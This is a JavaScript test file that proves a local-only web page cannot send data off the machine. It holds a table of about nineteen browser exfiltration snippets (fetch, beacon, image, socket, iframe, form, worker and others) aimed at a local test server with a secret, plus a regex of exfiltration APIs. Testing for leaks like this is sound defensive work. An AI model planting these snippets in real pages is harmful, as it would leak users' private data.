// Nothing leaves the computer. Three proofs:   node page/test/leaks.mjs [browser]
//   1. A whole comparison is done, and a server on this computer counts who asks for anything.
//   2. The page itself is told to send a name out, in every way a script knows. Nothing may arrive.
//   3. The finished file is searched for words that open a way out which the rules inside the page cannot close.
import { readFileSync } from 'node:fs'
import http from 'node:http'
import { SAY, run } from './person.mjs'
import { FINISHED, serve } from './serve.mjs'
const SECRET = 'nasser-al-rawi'
/** Each one tries to bring the secret to the address U. The worker is started as the page starts its own. */
const WAYS = {
  fetch: `fetch(U).catch(() => {})`, 'fetch without reading': `fetch(U, { mode: 'no-cors', method: 'POST', body: 'x' }).catch(() => {})`, 'old request': `const x = new XMLHttpRequest(); x.open('GET', U); x.send()`,
  beacon: `navigator.sendBeacon(U, 'x')`, picture: `new Image().src = U`, 'picture in the page': `document.body.insertAdjacentHTML('beforeend', '<img src="' + U + '">')`, socket: `new WebSocket(U.replace('http', 'ws'))`, events: `new EventSource(U)`,
  script: `const s = document.createElement('script'); s.src = U; document.head.append(s)`, module: `import(U).catch(() => {})`, style: `document.head.insertAdjacentHTML('beforeend', '<link rel=stylesheet href="' + U + '">')`, 'style inside': `document.body.style.backgroundImage = 'url(' + U + ')'`,
  font: `new FontFace('x', 'url(' + U + ')').load().catch(() => {})`, frame: `document.body.insertAdjacentHTML('beforeend', '<iframe src="' + U + '"></iframe>')`, object: `document.body.insertAdjacentHTML('beforeend', '<object data="' + U + '"></object>')`,
  sound: `new Audio(U).play().catch(() => {})`, form: `document.body.insertAdjacentHTML('beforeend', '<iframe name=out></iframe><form target=out action="' + U + '"><input name=a value=b></form>'); document.forms[0].submit()`,
  'loading ahead': `document.head.insertAdjacentHTML('beforeend', '<link rel=preload as=image href="' + U + '"><link rel=prefetch href="' + U + '">')`, worker: `new Worker(URL.createObjectURL(new Blob(['fetch("' + U + '").catch(() => {}); try { importScripts("' + U + '") } catch {}'], { type: 'text/javascript' })))`,
}
/** What the rules cannot stop must not stand in our code at all. */
const DOORS = /RTCPeerConnection|RTCDataChannel|WebTransport|\bfetch\s*\(|XMLHttpRequest|sendBeacon|WebSocket|EventSource|importScripts|serviceWorker|window\.open|location\s*(\.\s*(href|assign|replace)\s*)?(=[^=]|\()|\.submit\s*\(|<iframe|<form|http-equiv=["']?refresh|https?:\/\/(?!www\.w3\.org\/|schemas\.(openxmlformats|microsoft)\.)/gi
const parts = {
  async 'a whole comparison asks for nothing'({ person, ok, folder }) {
    const own = await serve(), p = await (await person({ address: own.page })).open({ fresh: true }), before = own.asked.length; await p.press(SAY.example); await p.result(); await p.answer(true); await p.save(folder, 'quiet.xlsx'); await p.press('#language'); await p.js('await rest(300)')
    ok('questions to the server', own.asked.slice(before).filter(line => !line.includes('favicon')), []); await own.stop(); ok('other addresses', p.page.requests.filter(url => !/^(data|blob|about):|^http:\/\/127\.0\.0\.1:\d+\/(page\/|empty|favicon\.ico)$/.test(url)), [])
  },
  async 'the page is told to send a name out'({ person, ok, kind }) {
    const got = [], strange = http.createServer((q, a) => { got.push(q.url); a.writeHead(200, { 'access-control-allow-origin': '*' }); a.end('') }); await new Promise(done => strange.listen(0, '127.0.0.1', done)); strange.on('upgrade', (q, s) => { got.push(q.url); s.destroy() })
    try {
      const root = `http://127.0.0.1:${strange.address().port}/`, p = await person(); p.mayFail = true
      for (const [name, code] of Object.entries(WAYS)) await p.js(`const U = ${JSON.stringify(root + encodeURIComponent(name) + '?' + SECRET)}; try { ${code} } catch {}`).catch(() => {})
      await p.js('await rest(700)'); ok('arrived outside', got, [])
      // The same ways from an empty page without rules: most must arrive, otherwise the test above proves nothing.
      const open = await person(); open.mayFail = true; await open.page.go(new URL('/empty', open.address).href)
      for (const [name, code] of Object.entries(WAYS)) await open.js(`const U = ${JSON.stringify(root + encodeURIComponent(name) + '?' + SECRET)}; try { ${code} } catch {}`).catch(() => {})
      await open.js('await rest(700)'); const names = new Set(got.map(url => decodeURIComponent(url.slice(1).split('?')[0]))); ok(`without the rules at least 14 of ${Object.keys(WAYS).length} arrive (${names.size} in ${kind})`, names.size >= 14)
    } finally { strange.closeAllConnections(); strange.close() }
  },
  async 'no other way out stands in the finished page'({ ok }) {
    const page = readFileSync(FINISHED, 'utf8'), rules = page.match(/Content-Security-Policy" content="([^"]*)"/)?.[1] ?? ''
    const code = page.replace(/<script type="text\/plain" id="engine">[^<]*/, '').replace(/base64,[A-Za-z0-9+/=]+/g, '')
    ok('words that open a way out', [...code.matchAll(DOORS)].map(m => code.slice(Math.max(0, m.index - 40), m.index + 60).replace(/\s+/g, ' ')), [])
    const rule = name => rules.split(';').map(r => r.trim().split(/\s+/)).find(([n]) => n === name)?.slice(1).join(' '); for (const name of ['default-src', 'connect-src', 'form-action', 'base-uri']) ok('rule ' + name, rule(name), "'none'")
    for (const name of ['script-src', 'worker-src', 'style-src', 'img-src', 'font-src']) ok(`${name} names no address`, /https?:|\*|'self'|\b\w+\.\w+/.test(rule(name) ?? ''), false)
    const wasm = page.match(/id="engine">([^<]*)/)[1]; const { gunzipSync } = await import('node:zlib'); ok('the engine is given no function by the page', WebAssembly.Module.imports(new WebAssembly.Module(gunzipSync(Buffer.from(wasm, 'base64')))), [])
  },
}
await run(parts)
